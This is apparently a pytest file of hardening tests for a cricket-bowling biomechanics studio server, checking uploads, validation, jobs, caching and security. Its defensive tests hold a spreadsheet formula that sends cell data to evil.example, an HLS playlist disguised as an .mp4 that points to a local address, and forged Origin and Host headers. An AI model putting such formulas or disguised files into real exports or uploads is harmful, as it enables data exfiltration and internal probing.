"""Studio v6 server hardening tests (ServerAudit F-01 to F-28, UX U3 and U10).

All studio tests share one seeded data folder per test session (see `conftest.py`). The GPU worker is replaced by
a fake that speaks the real `/health` and `/infer` contract, built from the real Steyn pose fixture.
"""

from __future__ import annotations

import io
import json
from pathlib import Path
import time
from typing import Any, Dict, List

import cv2
from fastapi.testclient import TestClient
import numpy as np
import pytest

from bowling_biomech.server.app import create_app
from bowling_biomech.server.recompute import REAL_SIDE_SAMPLES
from conftest import make_client, wait_for_job

FIXTURES = Path(__file__).resolve().parent / "fixtures"


# ---- helpers -------------------------------------------------------------------------------------------------

def _write_clip(path: Path, n_frames: int = 40, size: tuple[int, int] = (640, 360), fps: float = 30.0) -> Path:
    w, h = size
    vw = cv2.VideoWriter(str(path), cv2.VideoWriter_fourcc(*"mp4v"), fps, (w, h))
    for i in range(n_frames):
        img = np.full((h, w, 3), 30, dtype=np.uint8)
        cv2.rectangle(img, (0, int(h * 0.6)), (w, h), (60, 110, 60), -1)
        cx = int(40 + i * (w - 80) / max(n_frames - 1, 1))
        cv2.circle(img, (cx, int(h * 0.45)), 18, (230, 230, 230), -1)
        cv2.putText(img, str(i), (10, 30), cv2.FONT_HERSHEY_SIMPLEX, 1.0, (255, 255, 255), 2)
        vw.write(img)
    vw.release()
    return path


class FakeWorker:
    """Speaks the GPU worker contract. Modes: ok, extra_frames, fewer_frames_with_audit, engine_500."""

    def __init__(self) -> None:
        z = np.load(FIXTURES / "steyn_nlf_fixture.npz", allow_pickle=False)
        self.j3 = z["joints3d_cam_m"].astype(np.float32)
        self.unc = z["joint_uncertainties_m"].astype(np.float32)
        self.jin = z["joint_in_frame"].astype(np.bool_)
        self.calls: List[Dict[str, Any]] = []
        self.mode = "ok"
        self.extra_npz: Dict[str, Any] = {}

    def _npz(self, n: int, audit_idx: List[int] | None) -> bytes:
        pick = np.linspace(0, len(self.j3) - 1, n).round().astype(int)
        j3 = self.j3[pick]
        K = np.array([[500.0, 0.0, 320.0], [0.0, 500.0, 180.0], [0.0, 0.0, 1.0]])
        z_safe = np.maximum(j3[:, :, 2:3], 0.2)
        j2 = np.einsum("ij,tkj->tki", K, j3)[:, :, :2] / z_safe
        extra: Dict[str, Any] = {}
        if audit_idx is not None:
            from bowling_biomech.schemas import VideoAudit

            audit = VideoAudit(
                video_path="worker.mp4", width=640, height=360, fps=30.0, container_fps=30.0, num_frames=len(audit_idx),
                raw_num_frames=len(audit_idx), duration_s=len(audit_idx) / 30.0, median_laplacian_var=200.0,
                blur_grade="crisp", fps_grade="standard_30", est_arm_deg_per_frame=76.0, est_ball_m_per_frame=1.3,
                timebase_status="verified_native", source_frame_indices=audit_idx,
            )
            extra["audit_json"] = np.array(audit.model_dump_json())
        buf = io.BytesIO()
        np.savez_compressed(
            buf,
            joints3d_cam_m=j3,
            joints2d_px=j2.astype(np.float32),
            joint_uncertainties_m=self.unc[pick],
            joint_in_frame=self.jin[pick],
            valid_mask=np.ones(n, dtype=np.bool_),
            detected_bowling_arm=np.array("right"),
            **extra,
            **{k: (v(n) if callable(v) else v) for k, v in self.extra_npz.items()},
        )
        return buf.getvalue()

    def post(self, url: str, files: Any = None, data: Any = None, timeout: Any = None) -> Any:
        import httpx

        self.calls.append(dict(data or {}))
        idx = json.loads(data["source_frame_indices_json"])
        if self.mode == "anchor_not_found":
            return httpx.Response(422, json={"detail": {"code": "anchor_not_found",
                                                        "message": "No person was found near the point you tapped.",
                                                        "hint": "Tap the middle of the bowler's body."}})
        if self.mode == "engine_500":
            return httpx.Response(500, json={"detail": {"code": "inference_failed", "message": "The pose engine failed on this clip.", "hint": None}})
        if self.mode == "old_worker_plain_500":
            return httpx.Response(500, text="Internal Server Error", headers={"content-type": "text/plain"})
        if self.mode == "extra_frames":
            return httpx.Response(200, content=self._npz(len(idx) + 10, None))
        if self.mode == "fewer_frames_with_audit":
            return httpx.Response(200, content=self._npz(len(idx) - 3, idx[:-3]))
        return httpx.Response(200, content=self._npz(len(idx), None))

    def get(self, url: str, timeout: Any = None) -> Any:
        import httpx

        return httpx.Response(200, json={"status": "warm", "busy": False, "queue_depth": 0, "model_sha256": "fake",
                                         "code_version": "test"})


@pytest.fixture
def fake_worker(monkeypatch: pytest.MonkeyPatch) -> FakeWorker:
    import httpx

    fw = FakeWorker()
    monkeypatch.setattr(httpx, "post", fw.post)
    monkeypatch.setattr(httpx, "get", fw.get)
    return fw


@pytest.fixture
def worker_client(studio_data_dir: Path, fake_worker: FakeWorker):
    app = create_app(data_root=studio_data_dir, seed_demo=True, gpu_worker_url="http://fake-worker")
    yield make_client(app)
    app.state.jobs.shutdown()


def _upload(client: TestClient, clip: Path, url: str = "/api/sessions/ses_demo/deliveries/upload", **fields: Any):
    with clip.open("rb") as fh:
        return client.post(url, files={"video": (clip.name, fh, "video/mp4")}, data={k: str(v) for k, v in fields.items()})


# ---- F-01 / F-02: user data survives ---------------------------------------------------------------------------

def test_notes_and_drawings_survive_recompute(studio_client: TestClient) -> None:
    did = "del_demo_side_240"
    assert studio_client.post(f"/api/deliveries/{did}/notes", json={"body": "Keep the front leg braced"}).status_code == 200
    shapes = [{"id": "s1", "frame": 12, "type": "line", "points": [[1, 2], [3, 4]]}]
    assert studio_client.put(f"/api/deliveries/{did}/annotations", json={"annotations": shapes}).status_code == 200
    r = studio_client.post(f"/api/deliveries/{did}/recompute", json={"event_overrides": {"ffc_frame": 150}})
    assert r.status_code == 200
    det = studio_client.get(f"/api/deliveries/{did}").json()
    assert [n["body"] for n in det["notes"]] == ["Keep the front leg braced"]
    assert det["annotations"] == shapes


def test_sample_upgrade_keeps_notes_renames_and_deletions(studio_app: Any, studio_data_dir: Path) -> None:
    db = studio_app.state.db
    db.add_note("del_demo_side_240", "coach note")
    db.rename_delivery("del_demo_side_b2", "My renamed ball")
    db.delete_delivery("del_demo_side_b3")
    (studio_data_dir / "sessions" / "ses_demo" / ".demo_seed_version").write_text("5.2", encoding="utf-8")
    t0 = time.perf_counter()
    app2 = create_app(data_root=studio_data_dir, seed_demo=True)
    assert time.perf_counter() - t0 < 10.0
    db2 = app2.state.db
    assert [n["body"] for n in db2.list_notes("del_demo_side_240")] == ["coach note"]
    assert db2.get_delivery("del_demo_side_b2")["label"] == "My renamed ball"
    assert db2.get_delivery("del_demo_side_b3") is None
    app2.state.jobs.shutdown()


# ---- U3: honest samples ----------------------------------------------------------------------------------------

def test_samples_are_flagged_and_never_name_real_players(studio_client: TestClient) -> None:
    ses = studio_client.get("/api/sessions/ses_demo").json()["session"]
    assert ses["deliveries"] and all(d["is_sample"] for d in ses["deliveries"])
    for d in ses["deliveries"]:
        assert d["label"].startswith("Sample"), d["label"]
        assert not any(name in d["label"] for name in ("Steyn", "McGrath", "Glenn", "Dale"))
    mc = studio_client.get("/api/deliveries/del_real_mcgrath").json()
    assert mc["delivery"]["label"] == "Sample: incomplete clip (release not found)"
    assert mc["delivery"]["is_sample"] is True


# ---- F-03: fusion guards ---------------------------------------------------------------------------------------

def test_fuse_dual_refuses_same_delivery_collinear_and_cross_session(studio_client: TestClient) -> None:
    same = studio_client.post(
        "/api/sessions/ses_demo/fuse-dual", json={"delivery_id_a": "del_demo_side_240", "delivery_id_b": "del_demo_side_240"}
    )
    assert same.status_code == 409
    assert same.json()["detail"]["code"] == "fusion_refused"
    assert [r["code"] for r in same.json()["detail"]["reasons"]] == ["same_delivery"]

    collinear = studio_client.post(
        "/api/sessions/ses_demo/fuse-dual", json={"delivery_id_a": "del_demo_side_240", "delivery_id_b": "del_demo_side_b2"}
    )
    assert collinear.status_code == 409
    assert "cameras_too_similar" in [r["code"] for r in collinear.json()["detail"]["reasons"]]

    s2 = studio_client.post("/api/sessions", json={"bowler_name": "Other Bowler", "title": "Other nets"}).json()["session"]
    cross = studio_client.post(
        f"/api/sessions/{s2['id']}/fuse-dual", json={"delivery_id_a": "del_demo_side_240", "delivery_id_b": "del_demo_rear_240"}
    )
    assert cross.status_code == 409
    codes = [r["code"] for r in cross.json()["detail"]["reasons"]]
    assert "different_session" in codes and "different_bowler" in codes


# ---- F-28: security ----------------------------------------------------------------------------------------------

def test_foreign_origin_and_untrusted_host_are_rejected(studio_client: TestClient) -> None:
    evil = studio_client.get("/api/bowlers/bwl_demo/workload", headers={"Origin": "https://evil.example"})
    assert evil.status_code == 403
    assert evil.json()["detail"]["code"] == "foreign_origin"
    assert "access-control-allow-origin" not in evil.headers
    pre = studio_client.options(
        "/api/deliveries/del_demo_side_b2",
        headers={"Origin": "https://evil.example", "Access-Control-Request-Method": "DELETE"},
    )
    assert pre.status_code == 403 and "access-control-allow-origin" not in pre.headers
    same = studio_client.get("/api/bowlers", headers={"Origin": "http://localhost"})
    assert same.status_code == 200
    rebind = studio_client.get("/api/bowlers", headers={"Host": "attacker.example:8000"})
    assert rebind.status_code == 403 and rebind.json()["detail"]["code"] == "untrusted_host"
    assert same.headers["x-content-type-options"] == "nosniff"


def test_state_change_without_token_is_forbidden(studio_app: Any) -> None:
    raw = TestClient(studio_app, base_url="http://localhost")
    r = raw.post("/api/deliveries/del_demo_side_240/notes", json={"body": "x"})
    assert r.status_code == 403 and r.json()["detail"]["code"] == "bad_token"
    r2 = raw.delete("/api/bowlers/bwl_demo/workload/whatever", headers={"X-SPA-Token": "wrong"})
    assert r2.status_code == 403
    assert raw.get("/api/bowlers").status_code == 200
    token = raw.get("/api/session/bootstrap").json()["token"]
    assert len(token) >= 32
    ok = raw.post("/api/deliveries/del_demo_side_240/notes", json={"body": "x"}, headers={"X-SPA-Token": token})
    assert ok.status_code == 200


# ---- F-04 to F-08: jobs, ingest contract, inputs -------------------------------------------------------------

def test_upload_returns_202_and_job_completes_with_inputs_persisted(worker_client: TestClient, fake_worker: FakeWorker,
                                                                   tmp_path: Path) -> None:
    clip = _write_clip(tmp_path / "ball.mp4", n_frames=40)
    r = _upload(worker_client, clip, label="Net ball 1", bowling_arm="left", capture_fps_override=120)
    assert r.status_code == 202
    job_id = r.json()["job_id"]
    first = worker_client.get(f"/api/jobs/{job_id}").json()
    assert first["status"] in ("queued", "running", "done")
    job = wait_for_job(worker_client, job_id)
    assert job["status"] == "done", job
    assert job["error"] is None and job["progress"] == 1.0
    did = job["delivery_ids"][0]
    assert job["result"]["delivery_id"] == did

    form = fake_worker.calls[-1]
    n_idx = len(json.loads(form["source_frame_indices_json"]))
    assert form["bowling_arm"] == "left" and float(form["capture_fps_override"]) == 120.0

    det = worker_client.get(f"/api/deliveries/{did}").json()
    inputs = det["delivery"]["inputs"]
    assert inputs["bowling_arm"] == "left" and inputs["capture_fps_override"] == 120.0
    assert inputs["proxy_fps"] == 30.0 and inputs["frame_count"] == n_idx
    assert det["telemetry"]["num_frames"] == n_idx
    assert det["delivery"]["is_sample"] is False

    # Re-tracking is a job, reuses the stored arm and frame rate (F-08), and keeps notes (F-01)
    worker_client.post(f"/api/deliveries/{did}/notes", json={"body": "before retrack"})
    rt = worker_client.post(f"/api/deliveries/{did}/retrack-bowler", json={"anchor_xy_norm": [0.5, 0.5]})
    assert rt.status_code == 202
    assert wait_for_job(worker_client, rt.json()["job_id"])["status"] == "done"
    retrack_form = fake_worker.calls[-1]
    assert retrack_form["bowling_arm"] == "left" and float(retrack_form["capture_fps_override"]) == 120.0
    assert json.loads(retrack_form["anchor_xy_json"]) == [0.5, 0.5]
    assert [n["body"] for n in worker_client.get(f"/api/deliveries/{did}/notes").json()["notes"]] == ["before retrack"]


def test_tracking_gate_refusal_and_all_track_boxes(worker_client: TestClient, fake_worker: FakeWorker,
                                                   tmp_path: Path) -> None:
    def boxes(n: int) -> np.ndarray:
        b = np.full((2, n, 4), np.nan, dtype=np.float32)
        b[0, :] = [100.0, 50.0, 220.0, 330.0]
        b[1, : n // 2] = [400.04, 60.0, 470.0, 300.0]
        return b

    fake_worker.extra_npz = {"all_track_boxes_xyxy": boxes}
    clip = _write_clip(tmp_path / "ball.mp4", n_frames=40)
    job = wait_for_job(worker_client, _upload(worker_client, clip).json()["job_id"])
    assert job["status"] == "done", job
    det = worker_client.get(f"/api/deliveries/{job['delivery_ids'][0]}").json()
    tb = det["telemetry"]["all_track_boxes"]
    n = det["telemetry"]["num_frames"]
    assert len(tb) == 2 and len(tb[0]) == n
    assert tb[0][0] == [100.0, 50.0, 220.0, 330.0] and tb[1][0] == [400.0, 60.0, 470.0, 300.0] and tb[1][-1] is None
    assert det["fact_sheet"]["usable"] is True

    message = "We lost the bowler at 1.2 s. Tap the bowler to help us track them."
    fake_worker.extra_npz = {"tracking_gate_json": np.array(json.dumps({"status": "refused", "message": message}))}
    job2 = wait_for_job(worker_client, _upload(worker_client, clip).json()["job_id"])
    assert job2["status"] == "done", job2
    fs = worker_client.get(f"/api/deliveries/{job2['delivery_ids'][0]}").json()["fact_sheet"]
    assert fs["usable"] is False and fs["unusable_reason"] == message
    for group in ("metrics", "v5_metrics", "v6_metrics"):
        for key, m in fs[group].items():
            if m["observability"] == "refused":
                continue
            assert m["suppressed"] is True and m["value"] is None and m["suppression_reason"] == message, key
    assert fs["metrics"]["icc_elbow_legality_verdict"]["observability"] == "refused"


def test_retrack_anchor_frame_and_anchor_not_found(worker_client: TestClient, fake_worker: FakeWorker,
                                                   tmp_path: Path) -> None:
    clip = _write_clip(tmp_path / "ball.mp4", n_frames=40)
    did = wait_for_job(worker_client, _upload(worker_client, clip).json()["job_id"])["delivery_ids"][0]
    url = f"/api/deliveries/{did}/retrack-bowler"
    assert worker_client.post(url, json={"anchor_frame_idx": 3}).status_code == 422
    assert worker_client.post(url, json={"anchor_xy_norm": [0.5, 0.5], "anchor_frame_idx": 100000}).status_code == 422
    ok = wait_for_job(worker_client, worker_client.post(url, json={"anchor_xy_norm": [0.4, 0.5], "anchor_frame_idx": 7}).json()["job_id"])
    assert ok["status"] == "done" and ok["result"]["anchor_frame_idx"] == 7
    assert fake_worker.calls[-1]["anchor_frame_idx"] == "7"
    fake_worker.mode = "anchor_not_found"
    bad = wait_for_job(worker_client, worker_client.post(url, json={"anchor_xy_norm": [0.9, 0.1], "anchor_frame_idx": 2}).json()["job_id"])
    assert bad["status"] == "failed"
    assert bad["error"]["code"] == "anchor_not_found"
    assert bad["error"]["message"] == "No person was found near the point you tapped."


def test_frame_count_mismatch_fails_cleanly_and_leaves_no_files(worker_client: TestClient, fake_worker: FakeWorker,
                                                                studio_data_dir: Path, tmp_path: Path) -> None:
    fake_worker.mode = "extra_frames"
    clip = _write_clip(tmp_path / "ball.mp4", n_frames=40)
    job = wait_for_job(worker_client, _upload(worker_client, clip).json()["job_id"])
    assert job["status"] == "failed"
    assert job["error"]["code"] == "frame_count_mismatch" and job["error"]["hint"]
    assert not list((studio_data_dir / "sessions" / "ses_demo").glob("del_*/source*"))
    assert not list((studio_data_dir / "uploads" / ".incoming").iterdir())


def test_worker_frames_realign_with_warning(worker_client: TestClient, fake_worker: FakeWorker, tmp_path: Path) -> None:
    fake_worker.mode = "fewer_frames_with_audit"
    clip = _write_clip(tmp_path / "ball.mp4", n_frames=40)
    job = wait_for_job(worker_client, _upload(worker_client, clip).json()["job_id"])
    assert job["status"] == "done", job
    assert job["result"]["warnings"] and "re-aligned" in job["result"]["warnings"][0]
    det = worker_client.get(f"/api/deliveries/{job['delivery_ids'][0]}").json()
    assert det["delivery"]["inputs"]["frame_count"] == det["telemetry"]["num_frames"]


def test_engine_failure_is_a_plain_job_error(worker_client: TestClient, fake_worker: FakeWorker, studio_data_dir: Path,
                                            tmp_path: Path) -> None:
    fake_worker.mode = "engine_500"
    clip = _write_clip(tmp_path / "ball.mp4", n_frames=30)
    job = wait_for_job(worker_client, _upload(worker_client, clip).json()["job_id"])
    assert job["status"] == "failed"
    assert job["error"]["code"] == "engine_inference_failed"
    assert job["error"]["message"] == "The pose engine failed on this clip."
    before = {p.name for p in (studio_data_dir / "sessions" / "ses_demo").iterdir()}
    samples = {"del_demo_side_240", "del_demo_rear_240", "del_demo_side_b2", "del_demo_side_b3", "del_demo_side_b4",
               "del_demo_dual_240", "del_real_steyn", "del_real_indoor", "del_real_mcgrath",
               *(did for did, _, _ in REAL_SIDE_SAMPLES)}
    assert not any(n.startswith("del_") and n not in samples for n in before)


def test_old_worker_plain_text_500_becomes_a_plain_job_error(worker_client: TestClient, fake_worker: FakeWorker,
                                                             tmp_path: Path) -> None:
    fake_worker.mode = "old_worker_plain_500"
    clip = _write_clip(tmp_path / "ball.mp4", n_frames=30)
    job = wait_for_job(worker_client, _upload(worker_client, clip).json()["job_id"])
    assert job["status"] == "failed" and job["error"]["code"] == "engine_failed"
    assert "HTTP 500" in job["error"]["message"] and job["error"]["hint"]


def test_no_pose_engine_gives_plain_503_job_error(studio_client: TestClient, tmp_path: Path) -> None:
    clip = _write_clip(tmp_path / "ball.mp4", n_frames=30)
    job = wait_for_job(studio_client, _upload(studio_client, clip).json()["job_id"])
    assert job["status"] == "failed" and job["error"]["code"] == "engine_unavailable"
    assert "GPU_WORKER_URL" in job["error"]["hint"]


def test_job_cancel_and_unknown_job(studio_client: TestClient) -> None:
    assert studio_client.get("/api/jobs/job_nope").status_code == 404
    assert studio_client.post("/api/jobs/job_nope/cancel").status_code == 404


def test_upload_rejects_non_video_oversize_and_low_disk(studio_data_dir: Path, monkeypatch: pytest.MonkeyPatch,
                                                         tmp_path: Path) -> None:
    app = create_app(data_root=studio_data_dir, seed_demo=True)
    client = make_client(app)
    fake = tmp_path / "evil.mp4"
    fake.write_text("#EXTM3U\n#EXT-X-MEDIA-SEQUENCE:0\nhttp://127.0.0.1:1/x.ts\n", encoding="utf-8")
    r = _upload(client, fake)
    assert r.status_code == 415 and r.json()["detail"]["code"] == "not_a_video"
    bad_type = tmp_path / "notes.txt"
    bad_type.write_text("x", encoding="utf-8")
    assert _upload(client, bad_type).json()["detail"]["code"] == "unsupported_video"
    assert not list((studio_data_dir / "uploads" / ".incoming").iterdir())
    app.state.jobs.shutdown()

    monkeypatch.setenv("STUDIO_MAX_UPLOAD_MB", "1")
    small = create_app(data_root=studio_data_dir, seed_demo=True)
    big = tmp_path / "big.mp4"
    big.write_bytes(b"\0" * (3 * 1024 * 1024))
    r_big = _upload(make_client(small), big)
    assert r_big.status_code == 413 and r_big.json()["detail"]["code"] == "too_large"
    small.state.jobs.shutdown()

    monkeypatch.setenv("STUDIO_MAX_UPLOAD_MB", "512")
    monkeypatch.setenv("STUDIO_MIN_FREE_MB", str(10**9))
    full = create_app(data_root=studio_data_dir, seed_demo=True)
    clip = _write_clip(tmp_path / "ok.mp4", n_frames=10)
    r_full = _upload(make_client(full), clip)
    assert r_full.status_code == 507 and r_full.json()["detail"]["code"] == "disk_full"
    full.state.jobs.shutdown()


# ---- F-09: validation --------------------------------------------------------------------------------------------

@pytest.mark.parametrize(
    "body",
    [
        {"bowling_arm": "up"},
        {"capture_fps_override": -5},
        {"capture_fps_override": 0},
        {"capture_fps_override": 5000},
        {"mcc_landmarks_px": {"stump_middle_base": [1.0]}},
        {"mcc_landmarks_px": {"not_a_landmark": [1, 2], "a": [1, 2], "b": [1, 2], "c": [1, 2]}},
        {"event_overrides": {"br_frame": -100}},
        {"event_overrides": {"ffc_frame": 99999}},
        {"two_wickets_px": {"h_near_px": 1}},
        {"reset": ["not_a_field"]},
        {"unknown_field": 1},
    ],
)
def test_recompute_validation_returns_structured_4xx(studio_client: TestClient, body: Dict[str, Any]) -> None:
    r = studio_client.post("/api/deliveries/del_demo_side_240/recompute", json=body)
    assert r.status_code == 422, r.text
    detail = r.json()["detail"]
    assert detail["code"] == "invalid_input" and detail["message"] and "hint" in detail


def test_recompute_reset_clears_overrides_and_echoes_merge(studio_client: TestClient) -> None:
    url = "/api/deliveries/del_demo_side_240/recompute"
    r1 = studio_client.post(url, json={"capture_fps_override": 120.0, "event_overrides": {"ffc_frame": 150, "br_frame": 170}})
    assert r1.status_code == 200
    assert r1.json()["overrides"]["capture_fps_override"] == 120.0
    r2 = studio_client.post(url, json={"event_overrides": {"br_frame": None}})
    assert r2.json()["overrides"]["event_overrides"] == {"ffc_frame": 150.0}
    assert r2.json()["overrides"]["capture_fps_override"] == 120.0
    r3 = studio_client.post(url, json={"reset": ["capture_fps_override", "event_overrides"]})
    ov = r3.json()["overrides"]
    assert "capture_fps_override" not in ov and "event_overrides" not in ov
    assert "mcc_landmarks_px" in ov
    stored = studio_client.get("/api/deliveries/del_demo_side_240").json()["delivery"]["overrides"]
    assert stored == ov


def test_other_endpoints_validate_inputs(studio_client: TestClient) -> None:
    assert studio_client.get("/api/archetypes?arm=xyz").status_code == 422
    assert studio_client.post("/api/bowlers", json={"name": "A", "bowling_arm": "both"}).status_code == 422
    assert studio_client.post("/api/bowlers", json={"name": "A", "height_m": 3.1}).status_code == 422
    tall = studio_client.post("/api/bowlers", json={"name": "Height On Create", "height_m": 1.84}).json()["bowler"]
    assert studio_client.get(f"/api/bowlers/{tall['id']}").json()["bowler"]["height_m"] == pytest.approx(1.84)
    assert studio_client.post("/api/sessions", json={"title": "x", "bowler_name": "b", "age_band": "a" * 500}).status_code == 422
    future = studio_client.post("/api/bowlers/bwl_demo/workload", json={"log_date": "2099-01-01", "deliveries_count": 5})
    assert future.status_code == 422
    bad_date = studio_client.post("/api/bowlers/bwl_demo/workload", json={"log_date": "not-a-date", "deliveries_count": 5})
    assert bad_date.status_code == 422 and bad_date.json()["detail"]["fields"]
    assert studio_client.get("/api/deliveries/nope").json()["detail"]["code"] == "not_found"


# ---- U10: RPE is never invented ----------------------------------------------------------------------------------

def test_rpe_is_null_when_not_given(studio_client: TestClient) -> None:
    today = time.strftime("%Y-%m-%d", time.gmtime())
    r = studio_client.post("/api/bowlers/bwl_demo/workload", json={"log_date": today, "deliveries_count": 24})
    assert r.status_code == 200
    entry = r.json()["entry"]
    assert entry["rpe"] is None
    logs = studio_client.get("/api/bowlers/bwl_demo/workload").json()["logs"]
    assert next(l for l in logs if l["id"] == entry["id"])["rpe"] is None
    r2 = studio_client.post(
        "/api/bowlers/bwl_demo/workload",
        json={"log_date": today, "deliveries_count": 6, "rpe": 7, "spells": 2, "intensity": "hard"},
    )
    assert r2.status_code == 200
    assert {k: r2.json()["entry"][k] for k in ("rpe", "spells", "intensity")} == {"rpe": 7, "spells": 2, "intensity": "hard"}
    bad = studio_client.post("/api/bowlers/bwl_demo/workload", json={"log_date": today, "deliveries_count": 6, "intensity": "max"})
    assert bad.status_code == 422


def test_rpe_column_migrates_to_nullable(tmp_path: Path) -> None:
    import sqlite3

    from bowling_biomech.server.db import StudioDatabase

    db_path = tmp_path / "studio.db"
    con = sqlite3.connect(db_path)
    con.executescript(
        """
        CREATE TABLE bowlers (id TEXT PRIMARY KEY, name TEXT NOT NULL, bowling_arm TEXT NOT NULL DEFAULT 'right',
                              age_band TEXT NOT NULL DEFAULT 'adult', created_at TEXT NOT NULL);
        CREATE TABLE workload_logs (id TEXT PRIMARY KEY, bowler_id TEXT NOT NULL, log_date TEXT NOT NULL,
                                    deliveries_count INTEGER NOT NULL, session_type TEXT NOT NULL DEFAULT 'net',
                                    notes TEXT NOT NULL DEFAULT '', created_at TEXT NOT NULL,
                                    rpe INTEGER NOT NULL DEFAULT 6);
        INSERT INTO bowlers VALUES ('b1', 'B', 'right', 'adult', '2026-01-01');
        INSERT INTO workload_logs (id, bowler_id, log_date, deliveries_count, created_at, rpe)
            VALUES ('w1', 'b1', '2026-01-01', 30, '2026-01-01', 8);
        """
    )
    con.commit()
    con.close()
    db = StudioDatabase(db_path)
    assert db.list_workload_logs("b1")[0]["rpe"] == 8
    assert db.add_workload_log("b1", "2026-01-02", 12)["rpe"] is None
    assert [l["rpe"] for l in db.list_workload_logs("b1")] == [None, 8]


# ---- F-17: newest first, true counts ----------------------------------------------------------------------------

def test_progress_pages_newest_first_with_true_counts(studio_app: Any, studio_client: TestClient) -> None:
    db = studio_app.state.db
    b = studio_client.post("/api/bowlers", json={"name": "Paging Bowler"}).json()["bowler"]
    ses = db.create_session(b["id"], title="Paging nets")
    src = db.get_delivery("del_demo_side_240")
    ids = []
    for i in range(65):
        did = f"del_page_{i:03d}"
        db.upsert_delivery(did, ses["id"], f"Ball {i}", data_dir=src["data_dir"], video_path=src["video_path"],
                           proxy_path=src["proxy_path"], pipeline_mode="single_view_gpu_worker",
                           fact_sheet_json=src["fact_sheet_json"])
        ids.append(did)
    seen: List[str] = []
    cursor = None
    pages = 0
    while True:
        url = f"/api/bowlers/{b['id']}/progress?limit=30" + (f"&cursor={cursor}" if cursor else "")
        page = studio_client.get(url).json()
        assert page["total"] == 65 and page["bowler"]["delivery_count"] == 65
        seen.extend(d["id"] for d in page["deliveries"])
        pages += 1
        cursor = page["next_cursor"]
        if not cursor:
            break
    assert pages == 3
    assert seen == list(reversed(ids))
    assert studio_client.get(f"/api/bowlers/{b['id']}/progress?cursor=garbage").status_code == 422
    listed = next(x for x in studio_client.get("/api/bowlers").json()["bowlers"] if x["id"] == b["id"])
    assert listed["delivery_count"] == 65


# ---- F-18 / F-22: caches -----------------------------------------------------------------------------------------

def test_strobe_cache_is_invalidated_by_event_edits(studio_client: TestClient) -> None:
    url = "/api/deliveries/del_demo_side_240/strobe.jpg?w=800"
    r1 = studio_client.get(url)
    assert r1.status_code == 200 and r1.headers["content-type"] == "image/jpeg"
    etag1 = r1.headers["etag"]
    assert studio_client.get(url, headers={"If-None-Match": etag1}).status_code == 304
    rc = studio_client.post("/api/deliveries/del_demo_side_240/recompute", json={"event_overrides": {"br_frame": 150, "ffc_frame": 120}})
    assert rc.status_code == 200
    r2 = studio_client.get(url, headers={"If-None-Match": etag1})
    assert r2.status_code == 200 and r2.headers["etag"] != etag1
    assert r2.content != r1.content


def test_frame_cache_snaps_widths_and_refuses_out_of_range(studio_client: TestClient, studio_data_dir: Path) -> None:
    for w in (470, 475, 480):
        assert studio_client.get(f"/api/deliveries/del_demo_side_240/frame/10.jpg?w={w}").status_code == 200
    frames = list((studio_data_dir / "sessions" / "ses_demo" / "del_demo_side_240" / "frames").glob("f_*_10_w*.jpg"))
    assert len(frames) == 1
    r = studio_client.get("/api/deliveries/del_demo_side_240/frame/99999.jpg")
    assert r.status_code == 404 and r.json()["detail"]["code"] == "frame_out_of_range"


# ---- F-16: proxy timebase ----------------------------------------------------------------------------------------

def test_recompute_keeps_the_proxy_timebase(studio_client: TestClient) -> None:
    before = studio_client.get("/api/deliveries/del_real_steyn").json()["telemetry"]["proxy_fps"]
    assert before == 25.0
    r = studio_client.post("/api/deliveries/del_real_steyn/recompute", json={})
    assert r.status_code == 200 and r.json()["telemetry"]["proxy_fps"] == 25.0


# ---- F-23: CSV injection -----------------------------------------------------------------------------------------

def test_csv_export_neutralises_formula_labels(studio_app: Any, studio_client: TestClient) -> None:
    studio_app.state.db.rename_delivery("del_demo_side_240", 'Ball 1\n=HYPERLINK("http://evil.example/?x="&A1,"click")')
    body = studio_client.get("/api/deliveries/del_demo_side_240/export?format=csv").text
    assert not any(line.startswith(("=", "+", "@")) for line in body.splitlines())
    header = [l for l in body.splitlines() if l.startswith("# delivery_id=")][0]
    assert "\n" not in header and "Ball 1 =HYPERLINK" in header


# ---- F-11 to F-13: GPU worker ------------------------------------------------------------------------------------

def test_gpu_worker_reports_cold_and_refuses_inference_without_a_model(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from bowling_biomech.gpu_worker import worker

    monkeypatch.delenv("NLF_MODEL_PATH", raising=False)
    monkeypatch.setenv("GPU_WORKER_CACHE_DIR", str(tmp_path / "cache"))
    with TestClient(worker.app) as wc:
        deadline = time.monotonic() + 5
        h = wc.get("/health")
        while h.json()["status"] == "loading" and time.monotonic() < deadline:
            time.sleep(0.05)
            h = wc.get("/health")
        assert h.status_code == 503
        body = h.json()
        assert body["status"] == "cold" and body["load_error"] and body["code_version"] == worker.WORKER_CODE_VERSION
        clip = _write_clip(tmp_path / "w.mp4", n_frames=8)
        with clip.open("rb") as fh:
            r = wc.post("/infer", files={"video": ("w.mp4", fh, "video/mp4")})
        assert r.status_code == 503
        assert r.json()["detail"]["code"] == "model_unavailable"


def test_gpu_worker_input_validation_and_cache_eviction(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from fastapi import HTTPException

    from bowling_biomech.gpu_worker import worker

    with pytest.raises(HTTPException) as exc:
        worker._validate_params(0, None, None, None, "[[1,2],[3,4]]", None, None, 1, None, 20.12)
    assert exc.value.status_code == 422
    with pytest.raises(HTTPException):
        worker._validate_params(0, None, None, None, None, None, None, 64, None, 20.12)
    with pytest.raises(HTTPException):
        worker._validate_params(0, None, None, None, None, None, None, 1, "[5, 4, 3, 2, 1]", 20.12)
    ok = worker._validate_params(0, None, 120.0, "left", None, None, "[0.5, 0.5]", 1, "[0, 1, 2, 3, 4]", 18.0)
    assert ok["src_idx"] == [0, 1, 2, 3, 4] and ok["anchor"] == (0.5, 0.5)
    framed = worker._validate_params(0, None, None, None, None, None, "[0.5, 0.5]", 1, "[0, 1, 2, 3, 4]", 20.12, 4)
    assert framed["anchor_frame"] == 4
    with pytest.raises(HTTPException):
        worker._validate_params(0, None, None, None, None, None, "[0.5, 0.5]", 1, "[0, 1, 2, 3, 4]", 20.12, 5)
    with pytest.raises(HTTPException):
        worker._validate_params(0, None, None, None, None, None, None, 1, None, 20.12, 2)

    cache = tmp_path / "cache"
    cache.mkdir()
    for i in range(5):
        p = cache / f"nlf_{i}.npz"
        p.write_bytes(b"\0" * 1024)
        t = time.time() - 100 + i
        import os

        os.utime(p, (t, t))
    monkeypatch.setattr(worker, "_CACHE_MAX_BYTES", 2 * 1024)
    worker._evict_cache(cache)
    assert sorted(p.name for p in cache.glob("nlf_*.npz")) == ["nlf_3.npz", "nlf_4.npz"]


